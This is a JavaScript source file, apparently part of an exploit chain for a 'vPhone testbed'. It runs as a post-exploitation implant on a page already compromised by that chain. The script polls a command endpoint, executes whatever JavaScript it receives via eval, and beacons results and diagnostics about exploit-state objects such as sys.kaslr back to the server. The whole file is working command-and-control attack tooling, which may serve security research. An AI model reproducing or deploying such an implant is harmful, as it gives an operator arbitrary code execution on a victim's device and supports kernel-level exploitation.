/* vphone_kaslr_probe.js -- post-chain eval channel for the vPhone testbed.
 *
 * Loaded after native-call/sys_extras.js has attached window.sys.kaslr on a
 * held Guava/Lemon page.  Polls same-origin /eval-cmd.json, executes one
 * command at a time, and reports results via /beacon/vk/evalres:
 *   - small results via Image GET (the same channel the chain page uses);
 *   - large results via fetch POST (server logs the full body in evalres.jsonl).
 *
 * Diagnostics are posted before arming so a missing sys.kaslr/__pg/w18status
 * condition is visible in the beacon log instead of a silent timeout.
 */
(function () {
  "use strict";
  var CMD = "/eval-cmd.json", POLL = 300, MAXJS = 262144;
  var seen = {}, armed = false, nreq = 0, diagN = 0;

  function enc(s) { try { return encodeURIComponent(String(s)); } catch (e) { return "e"; } }
  function post(id, ok, v, t) {
    var meta = "id=" + enc(id) + "&ok=" + ok + "&t=" + t;
    var body = String(v);
    if (body.length <= 1400) {
      try {
        (new Image()).src = "/beacon/vk/evalres?" + meta + "&v=" + enc(body);
        return;
      } catch (e) {}
    }
    try {
      fetch("/beacon/vk/evalres?" + meta, {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: body,
        cache: "no-store",
        credentials: "same-origin"
      }).catch(function () {});
      return;
    } catch (e) {}
    try { navigator.sendBeacon("/beacon/vk/evalres?" + meta, body); } catch (e2) {}
  }
  function ser(x) {
    var t = typeof x;
    if (t === "bigint") return x.toString() + "n";
    if (t === "undefined") return "undefined";
    if (t === "function") return "function " + (x.name || "") + "()";
    if (t === "symbol") return x.toString();
    if (t === "string") return x;
    if (x === null || t !== "object") return String(x);
    if (x instanceof Error) return x.name + ": " + x.message;
    try {
      var ss = [];
      var s = JSON.stringify(x, function (k, v) {
        var tv = typeof v;
        if (tv === "bigint") return v.toString() + "n";
        if (v instanceof Error) return v.name + ": " + v.message;
        if (tv === "function") return "[function " + (v.name || "") + "]";
        if (v && tv === "object") {
          if (ss.indexOf(v) >= 0) return "[circular]";
          if (ss.length < 1000) ss.push(v);
        }
        return v;
      });
      return s === undefined ? String(x) : s;
    } catch (e) {
      try { return String(x); } catch (e2) { return "[unserializable]"; }
    }
  }
  function runCmd(c) {
    var id = String(c.id), js = String(c.js), t0 = Date.now();
    if (!id || seen[id]) return;
    seen[id] = 1;
    if (js.length > MAXJS) { post(id, 0, "refused: js too long (" + js.length + ")", 0); return; }
    post(id, 2, "started", 0);
    var done = false;
    function fin(ok, v) {
      if (done) return;
      done = true;
      post(id, ok, ser(v), Date.now() - t0);
    }
    try {
      var r;
      if (/\bawait\b/.test(js)) {
        var AF = Object.getPrototypeOf(async function () {}).constructor;
        r = new AF(js)();
      } else {
        r = (0, eval)(js);
      }
      if (r && typeof r.then === "function") {
        var to = setTimeout(function () {
          fin(0, "timeout " + (+c.timeoutMs || 3000) + "ms (promise still pending)");
        }, (+c.timeoutMs || 3000));
        r.then(function (v) { clearTimeout(to); fin(1, v); },
               function (e) { clearTimeout(to); fin(0, ser(e)); });
      } else {
        fin(1, r);
      }
    } catch (e) { fin(0, ser(e)); }
  }
  function poll() {
    nreq++;
    fetch(CMD + "?t=" + Date.now() + "-" + nreq, {
      cache: "no-store", credentials: "same-origin"
    }).then(function (r) {
      if (!r.ok) throw 0;
      return r.json();
    }).then(function (c) {
      if (c && c.id) runCmd(c);
    }).catch(function () {}).then(function () {
      setTimeout(poll, POLL);
    });
  }
  function diag() {
    var s = window.sys || window.NCSYS || null;
    var k = s && s.kaslr;
    var pg = window.__pg;
    var o = {
      sys: typeof window.sys, NCSYS: typeof window.NCSYS,
      sysKeys: s ? Object.keys(s).length : null,
      hasB2: !!(s && s.b2), hasCore: !!(s && s.coreipc), hasKaslr: !!k,
      pg: pg ? { g: pg.g, S: String(pg.S), pf: String(pg.pf || "") } : null,
      w18status: (typeof window.w18status !== "undefined" ? String(window.w18status) : "undefined"),
      w18ready: (typeof window.w18ready !== "undefined" ? window.w18ready : "undefined"),
      extras: window.__ncSysExtrasAuto || null,
      probeErr: window.__vkgProbeErr || null
    };
    return JSON.stringify(o);
  }
  function arm() {
    try {
      if (armed) return;
      var s = window.sys || window.NCSYS || null;
      var k = s && s.kaslr;
      var pg = window.__pg;
      var ws = (typeof window.w18status !== "undefined") ? String(window.w18status) : "ready";
      if (s && k && pg && pg.g === 1 && ws === "ready") {
        armed = true;
        var st = null;
        try { st = s.status ? s.status() : null; } catch (e) {}
        var info = {
          armed: true, href: String(location.href).slice(0, 400),
          pg: { g: pg.g, S: String(pg.S), pf: String(pg.pf || "") },
          S: st ? String(st.S) : null,
          w18status: (typeof window.w18status !== "undefined" ? window.w18status : null),
          w18ready: (typeof window.w18ready !== "undefined" ? window.w18ready : null),
          sysKeys: Object.keys(s).length,
          kaslrKeys: Object.keys(k),
          extras: window.__ncSysExtrasAuto || null,
          probeAt: Date.now()
        };
        post("arm", 1, JSON.stringify(info), 0);
        poll();
        return;
      }
      if (diagN < 12) {
        diagN++;
        post("diag-wait-" + diagN, 1, diag(), 0);
      }
    } catch (e) {
      try { post("diag-arm-err", 0, ser(e), 0); } catch (e2) {}
    }
    setTimeout(arm, 1000);
  }
  try { window.__vkgProbe = { armed: function () { return armed; }, seen: seen }; } catch (e) {}
  post("diag-load", 1, diag(), 0);
  setTimeout(arm, 250);
})();
